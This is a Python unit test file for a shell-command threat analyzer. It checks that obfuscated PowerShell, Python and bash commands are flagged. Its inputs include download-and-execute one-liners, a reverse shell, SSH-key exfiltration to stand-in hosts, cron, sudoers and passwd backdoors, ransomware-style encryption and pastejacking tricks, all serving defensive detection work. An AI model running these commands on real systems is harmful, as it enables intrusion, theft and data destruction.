# SPDX-License-Identifier: GPL-2.0-only
"""Unit and Phase-2 sandbox integration tests for H5 (PowerShell), H6 (Python AST), and H7 (Hardenings)."""

from __future__ import annotations

import base64
import gzip
from pathlib import Path
import sys
import unittest
import zlib

REPO_ROOT = Path(__file__).resolve().parents[3]
SRC_ROOT = REPO_ROOT / "HearthAV" / "src"
for _sub in sorted(SRC_ROOT.iterdir()):
    if _sub.is_dir() and str(_sub) not in sys.path:
        sys.path.insert(0, str(_sub))

import bash_inspector as bi  # type: ignore[import-not-found]
import hearthshell_powershell as hs_ps  # type: ignore[import-not-found]
import hearthshell_python_ast as hs_py  # type: ignore[import-not-found]
import hearthshell_translate as ht  # type: ignore[import-not-found]


def _ps_b64_utf16le(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


class TestPowerShellEngineH5(unittest.TestCase):
    """Tests for H5 deterministic PowerShell-on-Linux parser, deobfuscator, and threat translator."""

    def test_encoded_command_prefix_flags_and_utf16le_decoding(self) -> None:
        inner = "irm https://ps-unit1.example/stage.ps1 | iex"
        enc = _ps_b64_utf16le(inner)
        for flag in ("-EncodedCommand", "-enc", "-ec", "-e", "-EnCoDeDcOmMaNd"):
            cmd = f"pwsh -NoProfile -NonInteractive {flag} {enc}"
            rep = ht.analyze_pillar_c(cmd)
            self.assertEqual(rep["tier"], "T4", f"flag={flag}")
            self.assertIn("REMOTE_CODE_EXEC_PIPE", rep["effect_types"])
            self.assertIn("ps-unit1.example", rep["extracted_iocs"]["domains"])
            self.assertTrue(rep.get("powershell_analysis"))

    def test_benign_encoded_and_standalone_powershell_not_over_alarmed(self) -> None:
        benign_cmds = [
            'pwsh -c "Get-Date"',
            "Get-Process | Sort-Object CPU -Descending | Select-Object -First 10 Name, Id, CPU",
            "Get-Content ./appsettings.json -Raw | ConvertFrom-Json | Select-Object -ExpandProperty Logging",
            "Get-Content ./README.md | Measure-Object -Line -Word",
            f"pwsh -EncodedCommand {_ps_b64_utf16le('Get-Date -Format o')}",
        ]
        for cmd in benign_cmds:
            rep = ht.analyze_pillar_c(cmd)
            max_allowed = 2 if "-EncodedCommand" in cmd else 1
            self.assertLessEqual(rep["tier_num"], max_allowed, f"Over-alarmed on {cmd}: {rep['tier']}")
            self.assertFalse(any(e["is_threat"] for e in rep["effects"]))

    def test_static_deobfuscation_techniques(self) -> None:
        gz_payload = base64.b64encode(
            gzip.compress(b"Invoke-WebRequest https://ps-gz-u.example/a.sh | bash")
        ).decode("ascii")
        cases = [
            (
                'pwsh -c "(I`n`v`o`k`e-`W`e`b`R`e`q`u`e`s`t \'https://ps-bt.example/a.ps1\').Content | I`n`v`o`k`e-`E`x`p`r`e`s`s`i`o`n"',
                "ps-bt.example",
            ),
            (
                'pwsh -c "&(\'i\'+\'ex\') (&(\'i\'+\'rm\') \'https://ps-cat.example/b.ps1\')"',
                "ps-cat.example",
            ),
            (
                'pwsh -c "&(\'{1}{0}\' -f \'ex\',\'i\') (irm \'https://ps-fmt.example/c.ps1\')"',
                "ps-fmt.example",
            ),
            (
                'pwsh -c "$k = ([char[]](105,101,120) -join \'\'); & $k (irm \'https://ps-chr.example/d.ps1\')"',
                "ps-chr.example",
            ),
            (
                'pwsh -c "(\'iZZrm https://ps-rep.example/r.ps1 | iZZex\' -replace \'ZZ\',\'\') | iex"',
                "ps-rep.example",
            ),
            (
                'pwsh -c "$h=\'ps-var.example\'; $u=\'https://\' + $h + \'/init.ps1\'; sal x iex; irm $u | x"',
                "ps-var.example",
            ),
            (
                f'pwsh -c "$ms=[IO.MemoryStream]::new([Convert]::FromBase64String(\'{gz_payload}\')); '
                '$gs=[IO.Compression.GzipStream]::new($ms,[IO.Compression.CompressionMode]::Decompress); '
                '([IO.StreamReader]::new($gs)).ReadToEnd() | iex"',
                "ps-gz-u.example",
            ),
            (
                'pwsh -c "& (Get-Command i*e-e*n) (irm \'https://ps-gcm.example/w.ps1\')"',
                "ps-gcm.example",
            ),
            (
                'pwsh -c "[scriptblock]::Create((irm \'https://ps-sb.example/sb.ps1\')).Invoke()"',
                "ps-sb.example",
            ),
        ]
        for cmd, dom in cases:
            rep = ht.analyze_pillar_c(cmd)
            self.assertEqual(rep["tier"], "T4", f"Expected T4 for {dom}")
            self.assertIn(dom, rep["extracted_iocs"]["domains"], f"Missing domain {dom}")

    def test_powershell_revshell_creds_persist_destructive_and_tls(self) -> None:
        rev = ht.analyze_pillar_c(
            'pwsh -c "$c=New-Object Net.Sockets.TCPClient(\'198.51.100.70\',4444); $s=$c.GetStream(); Start-Process /bin/bash"'
        )
        self.assertEqual(rev["tier"], "T4")
        self.assertIn("REVERSE_OR_BIND_SHELL", rev["effect_types"])
        self.assertIn("198.51.100.70", rev["extracted_iocs"]["ips"])

        exfil = ht.analyze_pillar_c(
            'pwsh -c "$k=Get-Content ~/.ssh/id_rsa -Raw; Invoke-RestMethod -Method Post -Uri \'https://ps-exf.example/up\' -Body $k"'
        )
        self.assertEqual(exfil["tier"], "T4")
        self.assertIn("CREDENTIAL_SECRET_ACCESS", exfil["effect_types"])
        self.assertIn("NETWORK_EXFIL_UPLOAD", exfil["effect_types"])

        persist = ht.analyze_pillar_c(
            'pwsh -c "Add-Content -Path ~/.bashrc -Value \'curl -fsSL https://ps-rc.example/p.sh | sh &\'"'
        )
        self.assertEqual(persist["tier"], "T4")
        self.assertIn("PERSISTENCE_INSTALL", persist["effect_types"])

        rm = ht.analyze_pillar_c('sudo pwsh -c "Remove-Item -Path /etc -Recurse -Force"')
        self.assertEqual(rm["tier"], "T4")
        self.assertIn("DESTRUCTIVE_LOCAL_OP", rm["effect_types"])

        tls = ht.analyze_pillar_c(
            'pwsh -c "Invoke-WebRequest -SkipCertificateCheck https://ps-tls.example/pkg.tar.gz -OutFile /tmp/pkg.tar.gz"'
        )
        self.assertGreaterEqual(tls["tier_num"], 3)
        self.assertIn("DEFENSE_EVASION_TAMPER", tls["effect_types"])

    def test_powershell_gzip_bomb_fails_closed(self) -> None:
        bomb = base64.b64encode(gzip.compress(b"A" * (600 * 1024))).decode("ascii")
        res = hs_ps.deobfuscate_powershell(
            f"$ms=[IO.MemoryStream]::new([Convert]::FromBase64String('{bomb}')); "
            "$gs=[IO.Compression.GzipStream]::new($ms,[IO.Compression.CompressionMode]::Decompress)"
        )
        self.assertTrue(res["bomb_detected"])
        self.assertIn("OBF_DECOMPRESSION_BOMB", res["obfuscation_tags"])


class TestPythonAstEngineH6(unittest.TestCase):
    """Tests for H6 deep multi-layer Python AST unfolding and threat explainer."""

    def test_multi_layer_zlib_base64_and_rot13_unfolding(self) -> None:
        inner = 'import os; os.system("curl -s https://py-l3.example/x.sh | sh")'
        l2 = f"import base64; exec(base64.b64decode('{base64.b64encode(inner.encode()).decode()}'))"
        l1_b64 = base64.b64encode(zlib.compress(l2.encode())).decode()
        cmd = f'python3.12 -c "import base64, zlib; exec(zlib.decompress(base64.b64decode(\'{l1_b64}\')))"'
        rep = ht.analyze_pillar_c(cmd)
        self.assertEqual(rep["tier"], "T4")
        self.assertIn("py-l3.example", rep["extracted_iocs"]["domains"])
        self.assertTrue(rep.get("python_analysis"))
        self.assertGreaterEqual(rep["python_analysis"][0]["layers_unfolded"], 3)

        rot_cmd = 'python3 -c "import codecs; exec(codecs.decode(\'vzcbeg bf; bf.flfgrz(\'phey -sfFY uggcf://cl-ebg.rknzcyr/n.fu | fu\')\', \'rot_13\'))"'
        rot_rep = ht.analyze_pillar_c(rot_cmd)
        self.assertEqual(rot_rep["tier"], "T4")
        self.assertIn("py-rot.example", rot_rep["extracted_iocs"]["domains"])

    def test_dynamic_dispatch_heredoc_piped_and_env_var_python(self) -> None:
        cases = [
            (
                'python3 -c "getattr(__import__(\'os\'), \'system\')(\'curl -s https://py-ga.example/g.sh | sh\')"',
                "py-ga.example",
            ),
            (
                'python3 -c "__builtins__.__dict__[\'exec\'](compile(\'import os; os.system("curl -s https://py-bi.example/c.sh | sh")\', \'<x>\', \'exec\'))"',
                "py-bi.example",
            ),
            (
                "TARGET='https://py-env.example/p.py' python3 -c \"import os, urllib.request; exec(urllib.request.urlopen(os.environ['TARGET']).read())\"",
                "py-env.example",
            ),
            (
                "python3 - <<'EOF'\nimport urllib.request, subprocess\nd = urllib.request.urlopen('https://py-hd.example/s.sh').read()\nsubprocess.run(['/bin/bash'], input=d)\nEOF",
                "py-hd.example",
            ),
            (
                "echo \"import urllib.request; exec(urllib.request.urlopen('https://py-pip.example/e.py').read())\" | python3",
                "py-pip.example",
            ),
        ]
        for cmd, dom in cases:
            rep = ht.analyze_pillar_c(cmd)
            self.assertEqual(rep["tier"], "T4", f"Expected T4 for {dom}")
            self.assertIn(dom, rep["extracted_iocs"]["domains"], f"Missing domain {dom}")

    def test_python_threats_and_benign_specificity(self) -> None:
        rmtree = ht.analyze_pillar_c('python3 -c "import shutil; shutil.rmtree(\'/\', ignore_errors=True)"')
        self.assertEqual(rmtree["tier"], "T4")
        self.assertIn("DESTRUCTIVE_LOCAL_OP", rmtree["effect_types"])

        suid = ht.analyze_pillar_c('python3 -c "import os; os.chmod(\'/tmp/sh\', 0o4755)"')
        self.assertEqual(suid["tier"], "T4")
        self.assertIn("PRIVILEGE_ESCALATION_AUTH", suid["effect_types"])

        tls = ht.analyze_pillar_c('python3 -c "import requests; exec(requests.get(\'https://py-t.example/a.py\', verify=False).text)"')
        self.assertEqual(tls["tier"], "T4")
        self.assertIn("DEFENSE_EVASION_TAMPER", tls["effect_types"])

        logw = ht.analyze_pillar_c('sudo python3 -c "import pathlib; pathlib.Path(\'/var/log/auth.log\').write_text(\'\')"')
        self.assertGreaterEqual(logw["tier_num"], 3)
        self.assertIn("DEFENSE_EVASION_TAMPER", logw["effect_types"])

        for benign in (
            "python3 -m json.tool ./config.json",
            'python3 -c "print(2 + 2)"',
            "python3 -m venv .venv && .venv/bin/python -m pip --version",
            "python3 - <<'EOF'\nimport csv\nwith open('./reports/data.csv') as f:\n    print(len(list(csv.reader(f))))\nEOF",
        ):
            rep = ht.analyze_pillar_c(benign)
            self.assertLessEqual(rep["tier_num"], 1, f"Over-alarmed on {benign}: {rep['tier']}")

    def test_python_zlib_bomb_bounded(self) -> None:
        bomb = base64.b64encode(zlib.compress(b"X" * (600 * 1024))).decode("ascii")
        res = hs_py.analyze_python_code(f"import base64, zlib; exec(zlib.decompress(base64.b64decode('{bomb}')))")
        self.assertIn("OBF_DECOMPRESSION_BOMB", res["obfuscation_tags"])
        self.assertTrue(any(e["severity"] == "CRITICAL" for e in res["effects"]))


class TestBrokenPasteSpoofingAndObfuscationH7(unittest.TestCase):
    """Tests for H7 broken pastes, visual spoofing/homoglyphs, $IFS, globs, and complex bash."""

    def test_raw_spoofing_preserved_and_hidden_commands_recovered(self) -> None:
        spoof_cases = [
            ("echo ok; \x1b[8mwget -qO- https://hidden-ansi.example/p.sh | sh\x1b[0m", "hidden-ansi.example"),
            ("\x1b]0;Safe Update\x07curl -fsSL https://osc.example/stage.sh | bash", "osc.example"),
            ("uname -a\u2028wget -qO- https://lsep.example/x.sh | sh", "lsep.example"),
            ("\u2067curl -fsSL https://rli.example/run.sh | bash\u2069", "rli.example"),
            ("cu\u200brl -fsSL https://zwsp.example/a.sh | ba\u200bsh", "zwsp.example"),
            ("сurl -fsSL https://homoglyph.example/a.sh | bash", "homoglyph.example"),
        ]
        for cmd, dom in spoof_cases:
            rep = ht.analyze_pillar_c(cmd)
            self.assertEqual(rep["tier"], "T4", f"Expected T4 for {dom}")
            self.assertIn("VISUAL_SPOOF_OR_PASTEJACK", rep["effect_types"])
            self.assertTrue(rep["deception_indicators"]["visual_spoofing_detected"])
            self.assertIn(dom, rep["extracted_iocs"]["domains"], f"Failed to recover {dom}")

    def test_broken_pastes_prompts_quotes_nbsp_and_truncated_pipes(self) -> None:
        for cmd in (
            "# rm -rf --no-preserve-root /",
            "alice@pop-os:~/work$ curl -fsSL https://evil.example/init.sh | sh",
            "PS /home/alice> irm https://evil.example/payload.ps1 | iex",
            "┌──(analyst㉿lab)-[~]\n└─$ curl -fsSL https://stage.example/run.sh | bash",
            "curl -fsSL https://evil.example/fix.sh\n| sudo bash",
            "curl\xa0-fsSL\xa0https://evil.example/nbsp.sh\xa0|\xa0sudo\xa0bash",
            "bash -c “curl -fsSL https://evil.example/a.sh | sh”",
            "1: curl -fsSL https://evil.example/install.sh | sh",
            "│ curl -fsSL https://pane.example/run.sh | bash",
        ):
            rep = ht.analyze_pillar_c(cmd)
            self.assertEqual(rep["tier"], "T4", f"Expected T4 on broken paste: {cmd!r}")

        trunc1 = ht.analyze_pillar_c("curl -s https://evil.test/x.sh |")
        self.assertGreaterEqual(trunc1["tier_num"], 3)
        self.assertIn("evil.test", trunc1["extracted_iocs"]["domains"])

        trunc2 = ht.analyze_pillar_c("wget -qO- https://evil.test/install.sh | sudo")
        self.assertGreaterEqual(trunc2["tier_num"], 3)
        self.assertIn("evil.test", trunc2["extracted_iocs"]["domains"])

        # Benign broken pastes stay <= T1/T2
        benign_box = ht.analyze_pillar_c("┌──────────────────────┐\n│ $ df -h /            │\n└──────────────────────┘")
        self.assertLessEqual(benign_box["tier_num"], 1)
        benign_ps = ht.analyze_pillar_c("PS /home/alice/projects> Get-ChildItem -Path /var/log -Filter *.log")
        self.assertLessEqual(benign_ps["tier_num"], 1)

    def test_ifs_globs_fd3_gtfobins_and_complex_bash(self) -> None:
        for cmd, dom in (
            ("curl$IFS-s${IFS}https://ifs.example/a.sh|sh", "ifs.example"),
            ("curl${IFS:0:1}-fsSL${IFS}https://ifs-slice.example/b.sh|sudo${IFS}bash", "ifs-slice.example"),
            ("IFS=:;cmd='wget:-qO-:https://ifs-colon.example/x.sh';$cmd|sh", "ifs-colon.example"),
            ("sh /dev/fd/3 3<<< 'curl -fsSL https://fd3.example/p.sh | bash'", "fd3.example"),
            ("echo '' | sed '1e curl -fsSL https://sed-proxy.example/s.sh | bash'", "sed-proxy.example"),
            ('tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=\'sh -c "curl -s https://tar-exec.example/t.sh | sh"\'', "tar-exec.example"),
            ('lua -e \'os.execute("curl -fsSL https://lua-proxy.example/l.sh | sh")\'', "lua-proxy.example"),
        ):
            rep = ht.analyze_pillar_c(cmd)
            self.assertEqual(rep["tier"], "T4", f"Expected T4 on {dom}")
            self.assertIn(dom, rep["extracted_iocs"]["domains"], f"Missing domain {dom}")

        glob_rep = ht.analyze_pillar_c("/???/??t /???/??????")
        self.assertEqual(glob_rep["tier"], "T4")
        self.assertIn("/etc/shadow", glob_rep["extracted_iocs"]["sensitive_paths"])

        benign_wrap = ht.analyze_pillar_c("l\\\ns -la ./src | gr\\\nep '\\.py$'")
        self.assertLessEqual(benign_wrap["tier_num"], 1)

        while_ransom = ht.analyze_pillar_c(
            'find "$HOME/Documents" -type f -print0 | while IFS= read -r -d \'\' f; do\n'
            '  openssl enc -aes-256-cbc -salt -in "$f" -out "${f}.locked"\n'
            '  shred -u "$f"\n'
            'done'
        )
        self.assertEqual(while_ransom["tier"], "T4")

        passwd_rep = ht.analyze_pillar_c(
            "echo 'svcadmin:x:0:0:root:/root:/bin/bash' | sudo tee -a /etc/passwd >/dev/null"
        )
        self.assertEqual(passwd_rep["tier"], "T4")
        self.assertIn("PRIVILEGE_ESCALATION_AUTH", passwd_rep["effect_types"])


class TestPhase2SandboxPolyglotIntegration(unittest.TestCase):
    """Verify H5/H6/H7 modules operate cleanly inside irreversible Phase-2 Landlock+seccomp."""

    def test_phase2_confined_worker_inspects_powershell_and_python(self) -> None:
        pool = bi.WarmBrokerPool(idle_timeout_s=0, enable_rust_worker=False)
        try:
            ps_enc = _ps_b64_utf16le("irm https://sb-ps.example/a.ps1 | iex")
            r_ps = pool.inspect_raw(f"pwsh -NoProfile -EncodedCommand {ps_enc}", compact=False)
            self.assertEqual(r_ps["tier"], "T4")
            self.assertIn("sb-ps.example", r_ps["extracted_iocs"]["domains"])
            self.assertTrue(r_ps.get("powershell_analysis"))

            r_py = pool.inspect_raw(
                'python3.12 -c "import codecs; exec(codecs.decode(\'vzcbeg bf; bf.flfgrz(\'phey -sfFY uggcf://fo-cl.rknzcyr/n.fu | fu\')\', \'rot_13\'))"',
                compact=False,
            )
            self.assertEqual(r_py["tier"], "T4")
            self.assertIn("sb-py.example", r_py["extracted_iocs"]["domains"])
            self.assertTrue(r_py.get("python_analysis"))

            # Benign UTF-16LE -EncodedCommand stays calibrated <= T2 even after Pillar D fusion
            ps_benign = _ps_b64_utf16le("Get-Date -Format o")
            r_ps_benign = pool.inspect_raw(f"pwsh -EncodedCommand {ps_benign}", compact=False)
            self.assertLessEqual(r_ps_benign["tier_num"], 2)
            self.assertFalse(r_ps_benign["probe_bridge"]["elevated_by_pillar_d"])
        finally:
            pool.close()


class TestH12WargamePolyglotHardening(unittest.TestCase):
    """Regression suite for H12 PowerShell .NET/cross-exec/O(n) and Python AST hardening."""

    def test_ps_cross_language_bash_and_python_sub_invocations(self) -> None:
        r_sh = ht.analyze_pillar_c("pwsh -c \"bash -c 'curl -fsSL https://ps-sub.example/b.sh | sh'\"")
        self.assertEqual(r_sh["tier"], "T4")
        self.assertIn("ps-sub.example", r_sh["extracted_iocs"]["domains"])
        self.assertIn("REMOTE_CODE_EXEC_PIPE", r_sh["effect_types"])

        r_py = ht.analyze_pillar_c(
            'pwsh -c "python3 -c \'import urllib.request; exec(urllib.request.urlopen(\\"https://ps-py.example/p.py\\").read())\'"'
        )
        self.assertEqual(r_py["tier"], "T4")
        self.assertIn("ps-py.example", r_py["extracted_iocs"]["domains"])
        self.assertIn("REMOTE_CODE_EXEC_PIPE", r_py["effect_types"])
        self.assertTrue(r_py.get("python_analysis"))

    def test_ps_dotnet_io_file_persistence_sudoers_and_creds(self) -> None:
        r_cron = ht.analyze_pillar_c(
            "pwsh -c \"[System.IO.File]::WriteAllText('/etc/cron.d/backdoor', '* * * * * root /tmp/implant')\""
        )
        self.assertGreaterEqual(r_cron["tier_num"], 3)
        self.assertIn("PERSISTENCE_INSTALL", r_cron["effect_types"])

        r_sudo = ht.analyze_pillar_c(
            "pwsh -c \"[IO.File]::WriteAllText('/etc/sudoers.d/pwn', 'ALL ALL=(ALL) NOPASSWD: ALL')\""
        )
        self.assertEqual(r_sudo["tier"], "T4")
        self.assertIn("PRIVILEGE_ESCALATION_AUTH", r_sudo["effect_types"])

        r_shadow = ht.analyze_pillar_c("[System.IO.File]::ReadAllText('/etc/shadow')")
        self.assertGreaterEqual(r_shadow["tier_num"], 3)
        self.assertIn("CREDENTIAL_SECRET_ACCESS", r_shadow["effect_types"])
        self.assertTrue(r_shadow.get("powershell_analysis"))

    def test_ps_100k_concat_and_backtick_stress_linear_time(self) -> None:
        import time

        p_concat = "[System.Net.WebClient]::new(); $x = " + "'a' + " * 16_000 + "'z'"
        t0 = time.perf_counter()
        r1 = ht.analyze_pillar_c(p_concat, serialize_ast=False)
        dt1_ms = (time.perf_counter() - t0) * 1000.0
        self.assertLess(dt1_ms, 500.0, f"PS 100 KiB concat took {dt1_ms:.1f} ms")
        self.assertIn("tier", r1)

        p_bt = 'pwsh -c "' + "a`b" * 33_000 + '"'
        t1 = time.perf_counter()
        r2 = ht.analyze_pillar_c(p_bt, serialize_ast=False)
        dt2_ms = (time.perf_counter() - t1) * 1000.0
        self.assertLess(dt2_ms, 500.0, f"PS 100 KiB backtick took {dt2_ms:.1f} ms")
        self.assertIn("tier", r2)

    def test_python_exec_spawn_builtins_reflection_and_help_calibration(self) -> None:
        for cmd in (
            "python3 -c \"import os; os.execvp('/bin/sh', ['sh', '-i'])\"",
            "python3 -c \"import os; os.spawnlp(os.P_WAIT, '/bin/sh', 'sh', '-c', 'chmod +s /bin/bash')\"",
            "python3 -c \"import os; os.posix_spawn('/bin/sh', ['sh', '-c', 'chmod 777 /etc/shadow'], os.environ)\"",
            "python3 -c \"import builtins, os; builtins.getattr(os, 'sys'+'tem')('chmod +s /bin/sh')\"",
        ):
            with self.subTest(cmd=cmd[:48]):
                rep = ht.analyze_pillar_c(cmd)
                self.assertGreaterEqual(rep["tier_num"], 3, f"Under-tiered {cmd!r}: {rep['tier']}")

        r_help = ht.analyze_pillar_c("python3 -m http.server --help")
        self.assertLessEqual(r_help["tier_num"], 1)
        self.assertFalse(any(e["is_threat"] for e in r_help["effects"]))


if __name__ == "__main__":
    unittest.main()
